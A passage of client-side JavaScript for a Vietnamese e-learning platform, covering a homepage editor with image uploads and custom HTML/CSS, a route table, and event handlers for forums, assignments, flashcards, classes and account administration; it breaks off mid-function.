function heItem(k) { return k === 'stats' ? { num: '', label: '' } : k === 'progs' ? { ic: 'book', name: '', lead: '', d: '', tags: [], foot: '' } : k === 'feats' ? { ic: 'play', title: '', text: '', tag: '' } : { q: '', a: '' }; }
function landingPreview(L) {
  return `<div class="lp-pv-eye">${L.freeTag ? `<span class="lp-free-tag">${esc(L.freeTag)}</span> ` : ''}${esc(L.eyebrow)}</div>
    <h2 class="lp-pv-h1">${esc(L.title)}</h2><p class="lp-pv-lead">${esc(L.lead)}</p>
    <div class="lp-pv-stats">${(L.stats || []).map(s => `<div><strong>${esc(s.num)}</strong><span>${esc(s.label)}</span></div>`).join('')}</div>
    <div class="lp-pv-progs">${(L.progs || []).map(p => `<span class="lp-pv-chip">${ic(p.ic)}${esc(p.name)}</span>`).join('')}</div>`;
}
function hePreview() { const el = document.getElementById('home-preview'); if (el) el.innerHTML = landingPreview(HE.L); }
function vHomeEditor() {
  if (!heLoad()) return skeleton('Trang chủ');
  const L = HE.L, icons = HE.icons;
  const fld = (lbl, path, val, ph) => `<label class="field">${lbl}<input type="text" data-he="${path}" value="${esc(val || '')}" placeholder="${esc(ph || '')}"></label>`;
  const area = (lbl, path, val) => `<label class="field">${lbl}<textarea rows="2" data-he="${path}">${esc(val || '')}</textarea></label>`;
  const iconSel = (path, cur) => `<select data-he="${path}" aria-label="Biểu tượng" class="he-icsel">${icons.map(k => `<option value="${k}" ${k === cur ? 'selected' : ''}>${k}</option>`).join('')}</select>`;
  const hdr = (k, i, n) => `<div class="row between he-no"><span>#${i + 1}</span><span class="row" style="gap:4px;flex-wrap:nowrap"><button class="btn ghost sm" data-act="hemove" data-k="${k}" data-i="${i}" data-d="-1" ${i === 0 ? 'disabled' : ''} aria-label="Lên">↑</button><button class="btn ghost sm" data-act="hemove" data-k="${k}" data-i="${i}" data-d="1" ${i === n - 1 ? 'disabled' : ''} aria-label="Xuống">↓</button><button class="btn danger sm" data-act="hedel" data-k="${k}" data-i="${i}" aria-label="Xóa">${ic('x')}</button></span></div>`;
  const sec = (title, body) => `<section class="card he-sec"><h2>${title}</h2>${body}</section>`;
  const head = (key, h) => fld('Nhãn mục', key + '.kicker', h.kicker) + fld('Tiêu đề mục', key + '.title', h.title) + area('Mô tả mục', key + '.sub', h.sub);
  const add = (k, lbl) => `<button class="btn ghost sm he-add-btn" data-act="headd" data-k="${k}">${ic('plus')}${lbl}</button>`;
  const hero = sec('Phần đầu (hero)', fld('Nhãn “miễn phí”', 'freeTag', L.freeTag, 'Miễn phí 100%') + fld('Dòng nhỏ trên tiêu đề', 'eyebrow', L.eyebrow) + fld('Tiêu đề lớn', 'title', L.title) + area('Mô tả', 'lead', L.lead) + fld('Chữ trên nút đăng ký', 'cta1', L.cta1));
  const stats = sec('Số liệu', `<div class="he-items">${L.stats.map((s, i) => `<div class="he-grp">${hdr('stats', i, L.stats.length)}<div class="he-item"><input type="text" data-he="stats.${i}.num" value="${esc(s.num)}" placeholder="Số" style="max-width:120px"><input type="text" data-he="stats.${i}.label" value="${esc(s.label)}" placeholder="Nhãn"></div></div>`).join('')}</div>${add('stats', 'Thêm số liệu')}`);
  const progs = sec('Chương trình', head('progHead', L.progHead) + `<div class="he-items">${L.progs.map((p, i) => `<div class="he-grp">${hdr('progs', i, L.progs.length)}<div class="he-item">${iconSel('progs.' + i + '.ic', p.ic)}<input type="text" data-he="progs.${i}.name" value="${esc(p.name)}" placeholder="Tên chương trình"></div>${fld('Tóm tắt', 'progs.' + i + '.lead', p.lead)}${area('Mô tả', 'progs.' + i + '.d', p.d)}${fld('Thẻ (cách nhau dấu phẩy)', 'progs.' + i + '.tags', (p.tags || []).join(', '))}${fld('Ghi chú cuối', 'progs.' + i + '.foot', p.foot)}</div>`).join('')}</div>${add('progs', 'Thêm chương trình')}`);
  const feats = sec('Cách học', head('featHead', L.featHead) + `<div class="he-items">${L.feats.map((f, i) => `<div class="he-grp">${hdr('feats', i, L.feats.length)}<div class="he-item">${iconSel('feats.' + i + '.ic', f.ic)}<input type="text" data-he="feats.${i}.title" value="${esc(f.title)}" placeholder="Tên"></div>${area('Mô tả', 'feats.' + i + '.text', f.text)}${fld('Nhãn nhỏ', 'feats.' + i + '.tag', f.tag)}</div>`).join('')}</div>${add('feats', 'Thêm mục')}`);
  const faq = sec('Hỏi đáp', head('faqHead', L.faqHead) + `<div class="he-items">${L.faq.map((q, i) => `<div class="he-grp">${hdr('faq', i, L.faq.length)}${fld('Câu hỏi', 'faq.' + i + '.q', q.q)}${area('Trả lời', 'faq.' + i + '.a', q.a)}</div>`).join('')}</div>${add('faq', 'Thêm câu hỏi')}`);
  const gallery = sec('Ảnh trang chủ', `<p class="small muted">Tải ảnh lên rồi dùng làm <strong>ảnh hero</strong>, hoặc <strong>chèn vào HTML</strong>, hoặc sao chép URL. PNG/JPG/GIF/WebP, tối đa 5 MB.</p>
    <label class="btn ghost sm he-add-btn">${ic('image')}Tải ảnh lên<input type="file" id="home-img-up" accept="image/png,image/jpeg,image/gif,image/webp" multiple hidden></label>
    ${HE.imgs.length ? `<div class="he-gal">${HE.imgs.map(r => { const u = 'api/home-img?r=' + r; return `<figure class="he-gal-i"><img src="${u}" alt=""><div class="he-gal-a"><button class="btn ghost sm" data-act="hheroset" data-u="${u}" title="Dùng làm ảnh hero">Hero</button><button class="btn ghost sm" data-act="himgins" data-u="${u}" title="Chèn vào HTML">Chèn</button><button class="btn ghost sm" data-act="himgcopy" data-u="${u}" title="Sao chép URL">${ic('copy')}</button><button class="btn danger sm" data-act="himgdel" data-r="${r}" aria-label="Xóa">${ic('x')}</button></div></figure>`; }).join('')}</div>` : '<p class="xs muted">Chưa có ảnh nào.</p>'}
    <div class="row" style="align-items:center;gap:8px;margin-top:4px"><span class="small">Ảnh hero hiện tại:</span>${L.heroImg ? `<img src="${esc(L.heroImg)}" alt="" class="he-hero-thumb"><button class="btn ghost sm" data-act="hheroclear">Bỏ ảnh hero</button>` : '<span class="xs muted">không dùng (hiện cửa sổ minh họa mặc định)</span>'}</div>`);
  const code = sec('HTML &amp; CSS tùy chỉnh', `<p class="small muted">Thêm một khối nội dung riêng ở gần cuối trang. Chỉ nhận <strong>HTML an toàn</strong> (bỏ script, sự kiện, iframe…); ảnh phải là ảnh đã tải lên ở trên. CSS áp cho toàn trang chủ. <strong>JS bị chặn</strong> theo chính sách bảo mật (CSP) của nền tảng.</p>
    <label class="field">Khối HTML tùy chỉnh<textarea rows="5" data-he="html" placeholder='Ví dụ: <h2>Ưu đãi</h2><p>Khai giảng tháng 1.</p><img src="api/home-img?r=...">' style="font-family:var(--mono);font-size:.85rem">${esc(L.html || '')}</textarea></label>
    <label class="field">CSS tùy chỉnh<textarea rows="5" data-he="css" placeholder=".lp-custom h2 { color: #0f6cbd; }" style="font-family:var(--mono);font-size:.85rem">${esc(L.css || '')}</textarea></label>
    <p class="xs muted">Sau khi lưu, mở trang chủ ở cửa sổ ẩn danh (hoặc đăng xuất) để xem HTML/CSS tùy chỉnh.</p>`);
  return `<div class="page"><div class="page-head"><div><h1>Cấu hình homepage</h1><p class="sub">Chỉnh trang chủ công khai không cần code: sửa chữ, số liệu, chương trình, hỏi đáp; tải ảnh; thêm HTML/CSS an toàn. Nội dung văn bản luôn được hiển thị an toàn.</p></div>
     <div class="row"><a class="btn ghost" href="#/" target="_blank" rel="noopener">${ic('ext')}Xem trang</a><button class="btn ghost" data-act="hereset">Khôi phục mặc định</button><button class="btn" data-act="hesave">${ic('check')}Lưu thay đổi</button></div></div>
   <div class="he-wrap">
    <div class="he-edit">${hero}${gallery}${stats}${progs}${feats}${faq}${code}</div>
    <div class="he-side"><div class="small muted he-prev-h">Xem trước</div><div class="he-prev-wrap"><div class="he-prev" id="home-preview">${landingPreview(L)}</div></div></div>
   </div></div>`;
}
const VIEWS = { 'thao-luan': vForum, 'khoa-hoc': vCourses, 'khoa-cua-toi': vMyCourses, video: vVideo, flashcard: vFlash, 'lo-trinh': vRoadmap, 'lop-hoc': vClasses, 'tong-quan': vHome, 'gioi-thieu': vInfo, 'bai-tap': vAssign, 'thi-thu': vExam, lab: vLab, 'tinh-huong': vScn, ctf: vCtf, 'prompt-ai': vPrompt, 'xep-hang': vBoard, lop: vClass, 'hoc-vien': vStudents, 'tai-khoan': vAccounts, 'trang-chu': vHomeEditor };

/* ---------- sự kiện ---------- */
const ACT = {
  prlv(el) { prSave(); PR.lv = +el.dataset.n; PR.res = null; render(); const t = $('#pr-p'); if (t && innerWidth > 900) t.focus(); },
  prboard(el) { PR.board = el.dataset.k; render(); },
  async prcfg(el) { const c = Object.assign({}, D.aprompt.cfg); c[el.dataset.k] = !c[el.dataset.k];
    try { const r = await api('admin/prompt', { cfg: c }); D.aprompt.cfg = r.cfg; toast(el.dataset.k === 'open' ? (r.cfg.open ? 'Đã mở lại nộp bài' : 'Đã khóa nộp bài') : (r.cfg.reveal ? 'Học viên đã xem được prompt của nhau' : 'Đã ẩn prompt của người khác')); render(); } catch (e) { toast(e.message); } },
  async prrej(el) { try { await api('admin/prompt', { id: el.dataset.id, rejected: el.dataset.v === '1' }); toast(el.dataset.v === '1' ? 'Đã loại bài khỏi xếp hạng' : 'Đã khôi phục bài'); delete D.aprompt; render(); } catch (e) { toast(e.message); } },
  prref() { delete D.aprompt; delete D.prompt; render(); },
  lpgo(el) { const t = document.getElementById(el.dataset.to); if (t) t.scrollIntoView({ behavior: matchMedia('(prefers-reduced-motion: reduce)').matches ? 'auto' : 'smooth', block: 'start' }); },
  bell() { NOTIF.open = !NOTIF.open; paintBell(); if (NOTIF.open) loadNotifs(); },
  bellclose() { NOTIF.open = false; paintBell(); },
  async notifall() { NOTIF.items.forEach(n => { n.read = true; }); NOTIF.unread = 0; paintBell(); try { await api('notifs', {}); } catch (e) {} },
  async notifgo(el) { const n = NOTIF.items.find(x => x.id === el.dataset.id); if (n && !n.read) { n.read = true; NOTIF.unread = Math.max(0, NOTIF.unread - 1); api('notifs', { id: n.id }).catch(() => {}); }
    NOTIF.open = false; paintBell(); const l = el.dataset.link || ''; const m = /^#\/video\/([^?]+)/.exec(l);
    if (m) { const crs = (ME.courses || []).find(c => D[courseKey(c.id)] && D[courseKey(c.id)].videos.some(v => v.id === m[1])); if (crs) setCourse(crs.id); else { for (const c of (ME.courses || [])) { try { const d = await api('course?id=' + encodeURIComponent(c.id)); D[courseKey(c.id)] = d; if (d.videos.some(v => v.id === m[1])) { setCourse(c.id); break; } } catch (e) {} } } CMT.vid = ''; }
    if (l) { if (location.hash === l) { readRoute(); render(); } else location.hash = l; } },
  clsnew() { CLS_NEW = true; render(); const n = $('#cn-n'); if (n) n.focus(); },
  clsnewx() { CLS_NEW = false; render(); },
  crsnew() { CRS_NEW = true; render(); const n = $('#kn-n'); if (n) n.focus(); },
  crsnewx() { CRS_NEW = false; render(); },
  infoall() { INFO_ALL = !INFO_ALL; render(); },
  clsroster(el) { clsRoster(el.dataset.id); },
  rdall() { RD_ALL = !RD_ALL; render(); },
  anno() { AN.open = true; render(); }, annx() { AN.open = false; render(); },
  async annpost(el) {
    const c = curCourse(), v = id => ($('#' + id) || {}).value || '';
    el.disabled = true; try { await api('thread', { course: c.id, title: v('an-t'), body: v('an-b'), ann: true, classId: v('an-c'), pin: $('#an-p').checked }); AN.open = false; delete D['info:' + c.id]; FO.listKey = ''; toast('Đã đăng thông báo'); render(); } catch (e) { el.disabled = false; toast(e.message); }
  },
  async annunpin(el) { try { await api('thread/mod', { id: el.dataset.id, pinned: false }); asgDrop(); toast('Đã bỏ ghim'); render(); } catch (e) { toast(e.message); } },
  asgo() { AS.open = true; render(); const t = $('#as-t'); if (t) t.focus(); },
  asgst(el) { ASF.st = ASF.st === el.dataset.v ? 'all' : el.dataset.v; render(); },
  asgsub(el) { ASF.sub = el.dataset.v; render(); }, asgx() { AS.open = AS.edit = false; render(); }, asgedit() { AS.edit = !AS.edit; render(); },
  async asgsave(el) {
    const v = id => ($('#' + id) || {}).value || '', due = new Date(v('as-due')).getTime(), c = curCourse();
    if (!due) return toast('Hãy chọn hạn nộp.');
    el.disabled = true;
    try { const r = await api('admin/assign', Object.assign({ action: el.dataset.id ? 'update' : 'create', id: el.dataset.id, course: c.id, classId: v('as-c'), title: v('as-t'), desc: v('as-d'), due, max: Number(v('as-max')) || 10 })); AS.open = AS.edit = false; asgDrop(); toast(el.dataset.id ? 'Đã lưu' : 'Đã giao bài tập'); if (!el.dataset.id) location.hash = '#/bai-tap/' + r.assign.id; render(); } catch (e) { el.disabled = false; toast(e.message); }
  },
  async asgdel(el) { if (!confirm('Xóa bài tập này cùng toàn bộ bài nộp? Không khôi phục được.')) return; try { await api('admin/assign', { action: 'delete', id: el.dataset.id }); asgDrop(); toast('Đã xóa'); location.hash = '#/bai-tap'; } catch (e) { toast(e.message); } },
  async asggrade(el) {
    const sid = el.dataset.sid; el.disabled = true;
    try { await api('admin/grade', { sid, grade: $('#g-' + sid).value, feedback: $('#f-' + sid).value }); toast('Đã lưu điểm'); asgDrop(); render(); } catch (e) { el.disabled = false; toast(e.message); }
  },
  async asgsubmit(el) {
    const id = el.dataset.id, f = ($('#sb-f') || {}).files && $('#sb-f').files[0], text = $('#sb-t').value, url = $('#sb-u').value.trim();
    if (f && f.size > 20 * 1048576) return toast('Tệp lớn hơn 20 MB.');
    el.disabled = true; el.textContent = f ? 'Đang tải tệp lên…' : 'Đang nộp…';
    try {
      if (f) { const r = await fetch('api/assign-file?' + new URLSearchParams({ id, name: f.name }), { method: 'POST', headers: { 'Content-Type': 'application/octet-stream' }, body: f, credentials: 'same-origin' }); const d = await r.json().catch(() => ({})); if (!r.ok) throw new Error(d.error || 'Tải tệp thất bại.'); }
      await api('assign-submit', { id, text, url });
      toast('Đã nộp bài'); asgDrop(); render();
    } catch (e) { toast(e.message); el.disabled = false; el.textContent = 'Nộp bài'; }
  },
  gocourse(el, e) { if (e) e.preventDefault(); const k = ME.role !== 'admin' && (ME.classes || []).find(x => x.courseId === el.dataset.id); if (k) setClass(k.id); else setCourse(el.dataset.id); CMT.vid = ''; location.hash = '#/' + (el.dataset.to || ''); render(); },
  async joinfree(el) { const id = el.dataset.id; if (el.disabled) return; el.disabled = true;
    try { const r = await api('join-free', { course: id }); ME = r.user; delete D.courses; delete D.catalog; delete D.sum; const k = (ME.classes || []).find(x => x.courseId === id); if (k) setClass(k.id); else setCourse(id); toast('Đã tham gia khóa học'); loadNotifs(); location.hash = '#/gioi-thieu'; render(); }
    catch (err) { el.disabled = false; toast(err.message); } },
  joincode() { const f = $('#jn-c'); if (f) { f.scrollIntoView({ block: 'center', behavior: 'smooth' }); f.focus(); } },
  async viddone(el) { const c = curCourse(), d = D[courseKey(c.id)], v = d && d.videos.find(x => x.id === el.dataset.id); if (!v) return;
    try { const r = await api('video/done', { vid: v.id, on: !v.done }); v.done = r.done; const m = $('#vid-meta'); if (m) m.innerHTML = vidMeta(v, d); toast(r.done ? `Đã xem, +${d.videoPts} XP` : 'Đã bỏ đánh dấu'); delete D.board; delete D.courses; } catch (e) { toast(e.message); } },
  fonew() { FO.compose = !FO.compose; FO.focus = FO.compose ? 'fo-t' : ''; render(); },
  foref() { FO.tid = ''; render(); },
  foedit(el) { const kind = el.dataset.kind, id = el.dataset.id; if (!FO.th) return;
    if (kind === 'th') { const t = FO.th.thread; FO.dE = t.title || ''; FO.dE2 = t.body || ''; FO.focus = 'fo-et'; }
    else { const p = FO.th.posts.find(x => x.id === id); if (!p) return; FO.dE = p.text || ''; FO.focus = 'fo-ep'; }
    FO.edit = kind + id; FO.reply = null; render(); },
  foeditx() { FO.edit = ''; FO.dE = FO.dE2 = ''; render(); },
  foimgx(el) { const isReply = !!el.dataset.r, arr = isReply ? FO.rImgs : FO.imgs, ta = document.getElementById(isReply ? 'fo-r' : 'fo-c');
    if (ta) { if (isReply) FO.dR = ta.value; else FO.dC = ta.value; }
    arr.splice(+el.dataset.i, 1); FO.focus = isReply ? 'fo-r' : 'fo-c'; render(); },
  foreply(el) { const id = el.dataset.id, p = id && FO.th && FO.th.posts.find(x => x.id === id);
    if (!p) { FO.reply = null; FO.dR = ''; FO.rImgs = []; render(); return; }
    if (!FO.reply || FO.reply.id !== id) { FO.reply = p; FO.dR = p.mine ? '' : '@' + p.username + ' '; FO.rImgs = []; }
    FO.focus = 'fo-r'; render(); },
  async folike(el) {
    const T = FO.th; if (!T || T.err) return; const pid = el.dataset.post, o = pid ? T.posts.find(x => x.id === pid) : T.thread; if (!o) return;
    o.liked = !o.liked; o.likes = (o.likes || 0) + (o.liked ? 1 : -1); render(); // hiện ngay, đồng bộ lại theo máy chủ
    try { const r = await api('thread/like', pid ? { post: pid } : { id: T.thread.id }); o.liked = r.liked; o.likes = r.likes; FO.listKey = ''; } catch (e) { o.liked = !o.liked; o.likes += o.liked ? 1 : -1; toast(e.message); }
    render(); },
  async fodel(el) { const id = el.dataset.id; if (delArmed !== 'th' + id) { delArmed = 'th' + id; render(); setTimeout(() => { if (delArmed === 'th' + id) { delArmed = ''; render(); } }, 4000); return; }
    delArmed = ''; try { await api('thread/delete', { id }); FO.listKey = ''; toast('Đã xóa chủ đề'); location.hash = '#/thao-luan'; } catch (e) { toast(e.message); render(); } },
  async fopdel(el) { const id = el.dataset.id; if (delArmed !== 'p' + id) { delArmed = 'p' + id; render(); setTimeout(() => { if (delArmed === 'p' + id) { delArmed = ''; render(); } }, 4000); return; }
    delArmed = ''; try { await api('thread/post/delete', { id }); toast('Đã xóa bình luận'); foOpen(FO.tid); } catch (e) { toast(e.message); render(); } },
  async fomod(el) { try { await api('thread/mod', { id: el.dataset.id, [el.dataset.k]: el.dataset.v === '1' }); FO.listKey = ''; foOpen(el.dataset.id); } catch (e) { toast(e.message); } },
  cmtreply(el) { CMT.reply = el.dataset.id || ''; CMT.rdraft = ''; CMT.focus = CMT.reply ? 'cmt-r' : ''; paintCmt(); },
  async cmtdel(el) { const id = el.dataset.id; if (delArmed !== 'c' + id) { delArmed = 'c' + id; paintCmt(); setTimeout(() => { if (delArmed === 'c' + id) { delArmed = ''; paintCmt(); } }, 4000); return; }
    delArmed = ''; try { await api('comment/delete', { id }); loadCmt(CMT.vid); toast('Đã xóa bình luận'); } catch (e) { toast(e.message); paintCmt(); } },
  crsedit(el) { const c = (D.acourses || []).find(x => x.id === el.dataset.id); if (!c) return;
    MODAL = { html: `<div class="row between"><h2>Sửa khóa học</h2><button class="icon-btn" data-act="modalclose" aria-label="Đóng">${ic('x')}</button></div><form class="stack" data-form="crsedit" data-id="${c.id}">${crsFields('ke', c)}<div class="row"><button class="btn">Lưu</button><button type="button" class="btn ghost" data-act="modalclose">Hủy</button></div></form>` }; render(); },
  async crsdel(el) { const id = el.dataset.id; if (delArmed !== 'k' + id) { delArmed = 'k' + id; render(); setTimeout(() => { if (delArmed === 'k' + id) { delArmed = ''; render(); } }, 4000); return; } delArmed = ''; if (await crsAction({ action: 'delete', id })) { toast('Đã xóa khóa học'); render(); } },
  async vidmv(el) { if (await vidAction({ action: el.dataset.d, id: el.dataset.id })) render(); },
  videdit(el) { const c = (D.acourses || []).find(x => x.id === el.dataset.c), v = c && c.videos.find(x => x.id === el.dataset.id); if (!v) return;
    MODAL = { wide: true, html: `<div class="row between"><h2>Sửa video</h2><button class="icon-btn" data-act="modalclose" aria-label="Đóng">${ic('x')}</button></div><form class="stack" data-form="videdit" data-id="${v.id}">${vidFields('ve', v)}<div class="row"><button class="btn">Lưu</button><button type="button" class="btn ghost" data-act="modalclose">Hủy</button></div></form>` }; render(); },
  async viddel(el) { const id = el.dataset.id; if (delArmed !== 'v' + id) { delArmed = 'v' + id; render(); setTimeout(() => { if (delArmed === 'v' + id) { delArmed = ''; render(); } }, 4000); return; } delArmed = ''; if (await vidAction({ action: 'delete', id })) { toast('Đã xóa video'); render(); } },
  async urmcls(el) { if (await userAction(el.dataset.id, 'rmclass', { classId: el.dataset.c })) { delete D.classes; delete D.acourses; toast('Đã rút khỏi lớp'); render(); } },
  navopen() { navOpen = true; render(); }, navclose() { navOpen = false; render(); },
  theme() { const cur = document.documentElement.dataset.theme || (matchMedia('(prefers-color-scheme: dark)').matches ? 'dark' : 'light'), nx = cur === 'dark' ? 'light' : 'dark';
    document.documentElement.dataset.theme = nx; try { localStorage.setItem('ce-theme', nx); } catch (e) {} },
  async logout() { try { await api('logout', {}); } catch (e) {} ME = null; NOTIF.items = []; NOTIF.unread = 0; NOTIF.open = false; paintBell(); CMT.vid = ''; regErr = ''; regVals = {}; D = {}; X = { phase: 'setup' }; T = newTerm(); MODAL = ''; loginErr = ''; history.replaceState(null, '', '#/'); render(); },
  showpw(el) { const p = $('#lg-p'); if (p) p.type = el.checked ? 'text' : 'password'; },
  pwopen() { pwErr = ''; pwModal(); },
  async challenge(el, e) { e.preventDefault(); const w = window.open('', '_blank'); try { const d = await api('challenge-link'); if (w) { w.opener = null; w.location.href = d.url; } else location.href = d.url; } catch (err) { if (w) w.close(); toast(err.message); } },
  modalclose() { MODAL = ''; render(); },
  modalbg(el, e) { if (e.target === el) { MODAL = ''; render(); } },
  reload() { delete D.sum; delete D.classes; D.stu = {}; render(); },
  fsonly(el) { FS[el.dataset.d].only = el.dataset.v; render(); },
  fstart(el) { flashStart(el.dataset.d); },
  fmod(el) { FS.k.mod = String(el.dataset.m); FS.k.only = 'all'; flashStart('k'); },
  fflip() { flashFlip(); },
  fswipe(el) { flashFly(Number(el.dataset.v)); },
  fexit() { if (FL.phase === 'play') flashEnd(); FL = { phase: 'setup', course: FL.course }; delete D.fstate; render(); },
  fhome() { FL = { phase: 'setup', course: FL.course }; delete D.fstate; render(); },
  fnew() { const d = FL.deck; FL = { phase: 'setup', course: FL.course }; flashStart(d); },
  fagain() { const cards = FL.base.filter(c => FL.review.has(c.id)); flashBegin(FL.deck, shuffleArr(cards)); },
  ctcat(el) { CT.cat = el.dataset.v; render(); },
  ctlv(el) { CT.lv = Number(el.dataset.v); render(); },
  ctguide() { CT.guide = !CT.guide; render(); },
  tmput(el) { const card = el.closest('section'), i = card && card.querySelector('.ctm-in'); if (!i) return; i.value = el.dataset.v; i.focus(); i.setSelectionRange(i.value.length, i.value.length); },
  cthint(el) { const id = el.dataset.id; CT.hint[id] = (CT.hint[id] || 0) + 1; render(); },
  async rmlearn(el) { const id = el.dataset.c, on = !!el.dataset.on; try { D[rmKey(id)] = await api('roadmap', { course: id, m: Number(el.dataset.m), on }); toast(on ? 'Đã đánh dấu M' + el.dataset.m + ' là đã học' : 'Đã bỏ đánh dấu'); render(); } catch (e) { toast(e.message); } },
  async learn(el) { try { const r = await api('learned', { m: Number(el.dataset.m), on: !!el.dataset.on }); if (D.ov) D.ov.progress.learned = r.learned; toast(el.dataset.on ? 'Đã đánh dấu M' + el.dataset.m + ' là đã học' : 'Đã bỏ đánh dấu'); render(); } catch (e) { toast(e.message); } },
  codeshow(el) { showCode[el.dataset.id] = !showCode[el.dataset.id]; render(); },
  codecopy(el) { const c = (D.classes || []).find(x => x.id === el.dataset.id); if (!c) return; (navigator.clipboard ? navigator.clipboard.writeText(c.code) : Promise.reject()).then(() => toast('Đã sao chép mã lớp'), () => toast('Không sao chép được. Bấm Hiện rồi chép tay.')); },
  codegen(el) { const a = 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789', r = new Uint32Array(12); crypto.getRandomValues(r); const f = $('#' + el.dataset.p + '-c'); if (f) f.value = 'EDU-' + Array.from(r, x => a[x % a.length]).join('').replace(/(.{4})(?!$)/g, '$1-'); },
  clsview(el, e) { e.preventDefault(); CLS = el.dataset.id; try { localStorage.setItem('ce-class', CLS); } catch (x) {} delete D.sum; location.hash = '#/hoc-vien'; },
  async clsopen(el) { if (await clsAction({ id: el.dataset.id, action: 'open' })) { toast('Đã mở đăng ký'); render(); } },
  async clsclose(el) { if (await clsAction({ id: el.dataset.id, action: 'close' })) { toast('Đã đóng đăng ký'); render(); } },
  async clsfree(el) { const on = el.dataset.v === '1'; if (await clsAction({ id: el.dataset.id, action: 'free', free: on })) { toast(on ? 'Đã bật tham gia miễn phí' : 'Đã tắt tham gia miễn phí'); render(); } },
  headd(el) { const k = el.dataset.k; (HE.L[k] = HE.L[k] || []).push(heItem(k)); render(); },
  hedel(el) { const a = HE.L[el.dataset.k]; if (a) a.splice(+el.dataset.i, 1); render(); },
  hemove(el) { const a = HE.L[el.dataset.k], i = +el.dataset.i, j = i + (+el.dataset.d); if (!a || j < 0 || j >= a.length) return; [a[i], a[j]] = [a[j], a[i]]; render(); },
  async hesave() { try { const r = await api('admin/home', { home: { landing: HE.L } }); HE.L = r.home.landing || landingDefault(); HOMEC = null; toast('Đã lưu trang chủ'); render(); } catch (e) { toast(e.message); } },
  async hereset() { if (!confirm('Khôi phục trang chủ về mặc định? Nội dung đang chỉnh sẽ mất.')) return; try { await api('admin/home', { reset: true }); HE.L = landingDefault(); HOMEC = null; toast('Đã khôi phục mặc định'); render(); } catch (e) { toast(e.message); } },
  hheroset(el) { HE.L.heroImg = el.dataset.u; toast('Đã đặt ảnh hero (nhớ bấm Lưu).'); render(); },
  hheroclear() { HE.L.heroImg = ''; render(); },
  himgins(el) { HE.L.html = (HE.L.html ? HE.L.html + '\n' : '') + '<img src="' + el.dataset.u + '">'; toast('Đã chèn vào HTML tùy chỉnh.'); render(); },
  himgcopy(el) { const u = el.dataset.u; if (navigator.clipboard) navigator.clipboard.writeText(u).then(() => toast('Đã sao chép URL.'), () => toast(u)); else toast(u); },
  async himgdel(el) { if (!confirm('Xóa ảnh này khỏi kho?')) return; try { const res = await fetch('api/admin/home-img?del=' + encodeURIComponent(el.dataset.r), { method: 'POST', headers: { 'Content-Type': 'image/png' }, body: new Blob([], { type: 'image/png' }), credentials: 'same-origin' }); const r = await res.json(); if (!res.ok) throw new Error(r.error || 'Lỗi'); HE.imgs = r.images || []; toast('Đã xóa ảnh'); render(); } catch (e) { toast(e.message); } },
  async homeImgUpload(files) {
    const ok = { png: 1, jpeg: 1, jpg: 1, gif: 1, webp: 1 };
    for (const f of files) {
      let ext = (f.type.split('/')[1] || '').toLowerCase(); if (ext === 'jpeg') ext = 'jpeg';
      if (!ok[ext]) { toast('Bỏ qua ' + f.name + ' (không phải ảnh).'); continue; }
      if (f.size > 5 * 1048576) { toast('Bỏ qua ' + f.name + ' (>5 MB).'); continue; }
      try { const res = await fetch('api/admin/home-img?ext=' + ext, { method: 'POST', headers: { 'Content-Type': f.type }, body: f, credentials: 'same-origin' }); const r = await res.json(); if (!res.ok) throw new Error(r.error || 'Lỗi tải ảnh'); HE.imgs = r.images || HE.imgs; } catch (e) { toast(e.message); }
    }
    render();
  },
  async clsdel(el) { const id = el.dataset.id; if (delArmed !== id) { delArmed = id; render(); setTimeout(() => { if (delArmed === id) { delArmed = ''; render(); } }, 4000); return; } delArmed = ''; if (await clsAction({ id, action: 'delete' })) { toast('Đã xóa lớp'); render(); } },
  clsedit(el) { const c = D.classes.find(x => x.id === el.dataset.id);
    MODAL = { html: `<div class="row between"><h2>Sửa lớp</h2><button class="icon-btn" data-act="modalclose" aria-label="Đóng">${ic('x')}</button></div><form class="stack" data-form="clsedit" data-id="${c.id}">${clsFields('ce', c)}<p class="small muted">Đổi mã thì mã cũ hết hiệu lực ngay. Học viên đã đăng ký không bị ảnh hưởng.</p><div class="row"><button class="btn">Lưu</button><button type="button" class="btn ghost" data-act="modalclose">Hủy</button></div></form>` }; render(); },
  modsort(el, e) { if (e) e.preventDefault(); modSort = el.dataset.v; render(); },
  accby(el) { ACC_BY = el.dataset.v; render(); },
  hvsort(el) { const k = el.dataset.k; if (HV.sort === k) HV.dir = -HV.dir; else { HV.sort = k; HV.dir = k === 'name' ? 1 : -1; } render(); },
  acst(el) { AC.st = el.dataset.v; render(); },
  acnew() { AC.open = true; render(); const t = $('#mk-l'); if (t) t.focus(); },
  acnewx() { AC.open = false; render(); },
  cltab(el) { CL_TAB = el.dataset.v; render(); },
  hvst(el) { HV.st = el.dataset.v; render(); },
  hvopen(el) { location.hash = '#/hoc-vien/' + el.dataset.id; },
  async attopen(el) {
    try { const d = await api('admin/attempt?id=' + encodeURIComponent(el.dataset.id)), a = d.attempt;
      MODAL = { wide: true, html: `<div class="row between"><div><h2>${esc(d.name || '')}: ${a.mode === 'exam' ? 'bài thi' : 'luyện tập'} ${a.correct}/${a.n} (${a.pct}%)</h2><p class="small muted">${dt(a.endedAt)}${a.mod ? ' · M' + a.mod : ''}</p></div><button class="icon-btn" data-act="modalclose" aria-label="Đóng">${ic('x')}</button></div>
        <section class="card">${domBars(byModule(d.review))}</section>${reviewHtml(d.review)}` }; render();
    } catch (e) { toast(e.message); }
  },
  async ureset(el) { const r = await userAction(el.dataset.id, 'reset'); if (r) credModal([r], [], 'Mật khẩu tạm mới'); },
  async ustaff(el) { const on = el.dataset.on === '1'; if (await userAction(el.dataset.id, 'staff', { on })) { delete D.board; delete D.prompt; delete D.aprompt; toast(on ? 'Đã ẩn khỏi bảng xếp hạng' : 'Đã hiện lại trên bảng xếp hạng'); render(); } },
  async udisable(el) { if (await userAction(el.dataset.id, 'disable')) { toast('Đã khóa tài khoản'); render(); } },
  async uenable(el) { if (await userAction(el.dataset.id, 'enable')) { toast('Đã mở khóa tài khoản'); render(); } },
  async udelete(el) { const id = el.dataset.id; if (delArmed !== id) { delArmed = id; render(); setTimeout(() => { if (delArmed === id) { delArmed = ''; render(); } }, 4000); return; } delArmed = ''; if (await userAction(id, 'delete')) { toast('Đã xóa tài khoản. Bài thảo luận của người này hiện là "Ẩn danh".'); FO.listKey = ''; FO.tid = ''; render(); } },
  urename(el) { const r = D.stu[el.dataset.id].student;
